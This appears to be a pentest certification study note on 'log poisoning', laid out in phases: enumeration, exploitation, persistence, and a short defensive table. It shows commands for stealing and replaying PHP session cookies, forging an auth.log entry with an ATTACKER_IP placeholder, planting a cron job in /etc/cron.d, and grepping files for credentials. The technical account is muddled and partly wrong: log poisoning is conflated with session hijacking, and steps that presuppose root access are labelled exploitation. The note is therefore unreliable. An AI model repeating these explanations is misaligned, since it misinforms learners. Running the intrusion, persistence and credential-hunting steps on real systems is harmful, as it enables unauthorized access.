```markdown
---
tags:
  - cpts
  - penetration-testing
  - log-poisoning
date: "2023-10-18"
status: complete
difficulty: intermediate
---

# Log Poisoning

> **🎯 Objective:** Understand and exploit log poisoning techniques to gain unauthorized access.

---

## 📋 Overview

Log poisoning involves manipulating logs to inject malicious data, which can be used for various purposes such as session hijacking or privilege escalation. Common targets include PHP sessions, Apache logs, and SSH logs.

**Key Concepts:**
- Log Poisoning
- Session Hijacking
- User-Agent Manipulation
- Privilege Escalation

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sC -sV <TARGET_IP>
```

### Service-Specific Enumeration
```bash
curl -I http://<TARGET_IP>/phpmyadmin
grep 'User-Agent' /var/log/apache2/access.log
cat /var/lib/php/sessions/sess_*
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `sess_*` | PHP session files containing sensitive data |
| `/var/log/apache2/access.log` | Contains user-agent strings and other HTTP headers |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Insecure PHP session management | Allows session hijacking and privilege escalation | High |
| Unrestricted access to Apache logs | Reveals sensitive information such as user-agent strings | Medium |

### Misconfiguration Checklist
- [ ] Insecure PHP session files stored in world-readable directories
- [ ] Apache logs accessible without proper authentication

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Session Hijacking via PHP Sessions
```bash
# Identify a valid session ID from the target's PHP sessions directory
cat /var/lib/php/sessions/sess_<SESSION_ID>

# Use the stolen session to hijack user sessions
curl -I http://<TARGET_IP>/phpmyadmin -H "Cookie: PHPSESSID=<STOLEN_SESSION_ID>"
```

### Attack Vector 2: User-Agent Manipulation in Apache Logs
```bash
# Inject a malicious User-Agent string into the logs
curl -I http://<TARGET_IP> -H "User-Agent: Malicious-User-Agent"

# Search for the injected User-Agent string to confirm log poisoning
grep 'Malicious-User-Agent' /var/log/apache2/access.log
```

### Attack Vector 3: SSH Log Poisoning
```bash
# Inject a malicious entry into the SSH logs
echo "Accepted password for root from <ATTACKER_IP> port 1234 ssh2" >> /var/log/auth.log

# Confirm log poisoning by searching for the injected entry
grep 'root' /var/log/auth.log
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use stolen session to escalate privileges
curl -I http://<TARGET_IP>/phpmyadmin -H "Cookie: PHPSESSID=<STOLEN_SESSION_ID>"

# Exploit misconfigured logs for further access
grep 'password' /var/log/apache2/access.log
```

### Persistence & Lateral Movement
```bash
# Create a cron job to maintain persistence
echo "* * * * * echo 'Malicious-User-Agent' >> /var/log/apache2/access.log" > /etc/cron.d/persistent_log_poisoning

# Use SSH log poisoning for lateral movement
ssh root@<TARGET_IP> -o UserKnownHostsFile=/dev/null -o StrictHostKeyChecking=no
```

---

## 🗺️ Exam Mental Model

```text
Log Poisoning -> Session Hijacking -> Privilege Escalation
  |
Apache Logs -> User-Agent Manipulation -> Information Disclosure
  |
SSH Logs -> Log Injection -> Lateral Movement
```

> [!SUCCESS] Log Poisoning Rule of Thumb
> Always check for world-readable session files and accessible logs.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Session Hijacking via PHP Sessions | Monitor access to PHP sessions directory | Restrict file permissions on session storage directories |
| User-Agent Manipulation in Apache Logs | Use log monitoring tools for anomaly detection | Implement strict logging policies and secure log files |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Log poisoning can be used to inject malicious data into logs.
> 2. PHP session hijacking is a common technique in log poisoning attacks.
> 3. Monitoring and securing logs are crucial for preventing log poisoning.

---

## 🔗 Related Topics

- [[Log Management]]
- [[Session Hijacking]]
- [[User-Agent Manipulation]]

---

## 🧪 Practice

- [ ] HTB Room: LogPoison
- [ ] CTF Challenge: Apache Logs
- [ ] Reproduce exploit manually without tools
```